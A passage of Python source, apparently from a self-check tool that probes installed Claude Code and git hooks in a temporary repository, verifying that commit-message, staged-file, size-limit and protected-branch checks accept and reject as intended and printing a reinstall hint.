                rc, out, late = run_hook([script], start, at, plain, SESSION_WAIT)
                if late:
                    c.add(
                        "probe",
                        "fail",
                        f"session-check.py timed out: no answer within {SESSION_WAIT} "
                        "seconds, where Claude Code gives it 5",
                    )
                    break
                got = session_decision(rc, out)
                if got == "silent" and any(
                    e["hook"] == "session-check"
                    and e["rule"] == "session-check.timeout"
                    for e in read_events(state)
                ):
                    c.add(
                        "probe",
                        "warn",
                        f"session-check.py: the quick check timed out for {label}",
                        fix="run /kit again when the machine is less busy",
                    )
                    break
                results.append((label, want, got))
            if results:
                probe_results(c, "session-check.py", results)

        rc, _, _ = run(["git", "init", "-q", "--template=", repo], env=env)
        if rc != 0:
            c.add(
                "probe", "warn", "git hooks not probed: git init failed in a temp dir"
            )
            log_check()
            return
        good, bad = os.path.join(tmp, "good"), os.path.join(tmp, "bad")
        with open(good, "w", encoding="utf-8") as f:
            f.write("feat: add a probe\n")
        with open(bad, "w", encoding="utf-8") as f:
            f.write("updated some stuff\n")

        # Only the pre-commit and pre-merge-commit probes use this PATH. A slow
        # gitleaks must not spend the hook's timeout before the file size check
        # runs; pre-merge-commit asks its version with nothing staged, too.
        os.symlink("/usr/bin/true", os.path.join(tmp, "gitleaks"))
        staged_path = tmp + os.pathsep + env.get("PATH", os.defpath)

        def git_hook(rel: str, args: list[str], stdin: str = "", path: str = "") -> str:
            at = dict(env, PATH=path) if path else env
            rc, _, late = run_hook(
                [c.path(rel), *args], stdin, at, repo, SIZE_PROBE_TIMEOUT
            )
            if late:
                return "timed out"
            return "cannot start" if rc is None else "accept" if rc == 0 else "reject"

        def refusing_hook(rel: str, rule: str) -> str:
            """git_hook() for a check that refuses a staged file: a refusal
            counts only when it names its rule, and a hook that hangs is told
            apart. Its report is read as UTF-8, so it is asked for in UTF-8: a
            git hook writes for the terminal, in the encoding PYTHONIOENCODING
            names."""
            try:
                p = subprocess.run(
                    [c.path(rel)],
                    stdin=subprocess.DEVNULL,
                    capture_output=True,
                    encoding="utf-8",
                    errors="replace",
                    env=dict(env, PYTHONIOENCODING="utf-8", PATH=staged_path),
                    cwd=repo,
                    timeout=SIZE_PROBE_TIMEOUT,
                )
            except subprocess.TimeoutExpired:
                return "timed out"
            except OSError:
                return "cannot start"
            if p.returncode == 0:
                return "accept"
            if f"[{rule}]" in p.stderr:
                return "reject"
            return f"reject without [{rule}]"

        rel = "git-hooks/commit-msg"
        if rel not in c.broken:
            results = [
                ("a conventional message", "accept", git_hook(rel, [good])),
                ("a non-conventional message", "reject", git_hook(rel, [bad])),
            ]
            if probe_results(c, "commit-msg", results):
                expected.append(("commit-msg", "commit-msg.format"))
        # pre-commit and pre-merge-commit (run by `git merge`) both hold the
        # never-stage list and the file size limit: each lets an empty commit
        # through, then refuses a staged .env, and, with only that file staged,
        # a file over the limit.
        staged = {
            n: [("nothing staged", "accept", git_hook(rel, [], path=staged_path))]
            for n in ("pre-commit", "pre-merge-commit")
            if (rel := f"git-hooks/{n}") not in c.broken
        }
        cases = []  # (file, content, label, what is probed, rule)
        if not {"hooks/bash-guard.py", "config/never-stage.txt"} & c.broken:
            listed = "a path on the never-stage list"
            rule = "pre-commit.never-stage"
            cases.append((PROBE_LISTED, "PROBE=1\n", listed, "never-stage list", rule))
        if "hooks/filesize.py" not in c.broken:
            big = "a file over the size limit"
            rule = "pre-commit.file-size"
            cases.append((PROBE_BIG, PROBE_BIG_TEXT, big, "file size limit", rule))
        probed: list[str] = []  # the rules each hook was made to refuse
        for name, text, label, what, rule in cases if staged else ():
            rc, _, err = run(["git", "read-tree", "--empty"], env=env, cwd=repo)
            step = "read-tree"
            if rc == 0:
                with open(os.path.join(repo, name), "w", encoding="utf-8") as f:
                    f.write(text)
                rc, _, err = run(["git", "add", "-f", name], env=env, cwd=repo)
                step = "add"
            # Git supplies GITHEAD_<id> before MERGE_HEAD exists. The size
            # check reads its tree, so the staged tree can stand in for it.
            if rc == 0 and name == PROBE_BIG and "pre-merge-commit" in staged:
                step = "write-tree"
                rc, tree, err = run(["git", step], env=env, cwd=repo)
                if rc == 0:
                    env[f"GITHEAD_{tree.strip()}"] = "incoming"
            if rc != 0:
                why = (err.strip().splitlines() or ["no message"])[0]
                c.add(
                    "probe",
                    "warn",
                    f"{what} not probed: git {step} failed in a temp dir ({why})",
                    fix="run /kit again; if it stays, check that git can write to "
                    "the temp directory",
                )
                continue
            probed.append(rule)
            for n, results in staged.items():
                got = refusing_hook(f"git-hooks/{n}", rule)
                label_for_report = f"{label} staged" if got == "timed out" else label
                results.append((label_for_report, "reject", got))
        for n, results in staged.items():
            if probe_results(c, n, results):
                expected.extend((n, rule) for rule in probed)
        rel = "git-hooks/pre-push"
        if rel not in c.broken:
            a, z = "1" * 40, "0" * 40
            args = ["origin", "https://example.invalid/probe.git"]
            results = [
                (label, want, git_hook(rel, args, f"refs/heads/probe {a} {ref} {z}\n"))
                for ref, want, label in (
                    ("refs/heads/probe", "accept", "push of a branch"),
                    ("refs/heads/main", "reject", "push to main"),
                )
            ]
            if probe_results(c, "pre-push", results):
                expected.append(("pre-push", "pre-push.protected-branch"))
        log_check()


def repair_hint(c: Check) -> str:
    """The installer, with the choices the install was made with."""
    m = as_dict(c.manifest)
    checkout = str(m.get("checkout") or "")
    script = os.path.join(checkout, "scripts", "install.sh")
    keep = unknown = ""
    if installer_options:

        def hooks_now() -> str:
            return git_value("config", "--global", "--get", "core.hooksPath")

        keep = "".join(f" {o}" for o in installer_options.options(m, c.home, hooks_now))
    else:  # without installer_options.py the choices cannot be read: name them
        unknown = UNKNOWN_OPTIONS
    if shown_path(script) and os.path.isabs(script) and os.path.isfile(script):
        return f"bash {shlex.quote(script)}{keep}{unknown}"
    return f"bash scripts/install.sh{keep} in your pipelinekit checkout{unknown}"
